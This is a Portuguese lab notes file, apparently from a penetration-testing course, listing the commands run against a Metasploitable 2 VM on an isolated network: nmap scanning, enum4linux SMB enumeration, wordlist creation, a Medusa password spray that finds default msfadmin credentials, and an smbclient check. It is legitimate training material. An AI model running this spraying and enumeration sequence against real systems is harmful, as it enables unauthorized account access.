# Comandos utilizados no laboratório

Compilado dos comandos executados durante a prática, na ordem em que foram
usados. Todos os endereços IP referem-se ao ambiente de laboratório isolado
(rede *host-only* `192.168.56.0/24`).

---

## 1. Descoberta e conectividade

```bash
# No Metasploitable 2 — descobrir o endereço IP da máquina-alvo
ip a

# No Kali Linux — testar a conectividade com o alvo
ping -c 3 192.168.56.112
```

## 2. Reconhecimento de portas e serviços

```bash
# Mapear portas abertas, versões dos serviços e sistema operacional do alvo
# (-sV identifica versões; -O tenta detectar o SO, por isso exige sudo)
sudo nmap -sV -O 192.168.56.112
```

## 3. Enumeração de usuários (SMB)

```bash
# Enumerar usuários, grupos e compartilhamentos via SMB/RPC
enum4linux 192.168.56.112

# (opcional) Salvar a saída em arquivo para análise posterior
enum4linux 192.168.56.112 > enum4_output.txt
```

## 4. Criação das wordlists

```bash
# Wordlist de usuários (alvos do spray)
echo -e "user\nmsfadmin\nservice" > smb_users.txt

# Wordlist de senhas comuns (password spraying)
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```

## 5. Password spraying com Medusa (SMB)

```bash
# -h  host alvo
# -U  arquivo com a lista de usuários
# -P  arquivo com a lista de senhas
# -M  módulo do serviço (smbnt = SMB NT)
# -t  nº de logins simultâneos por host
# -T  nº de hosts testados em paralelo
medusa -h 192.168.56.112 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

Resultado obtido:

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.112 User: msfadmin
Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

## 6. Validação do acesso

```bash
# Listar os compartilhamentos SMB usando a credencial descoberta
smbclient -L 192.168.56.112 -U msfadmin
# (senha: msfadmin)
```
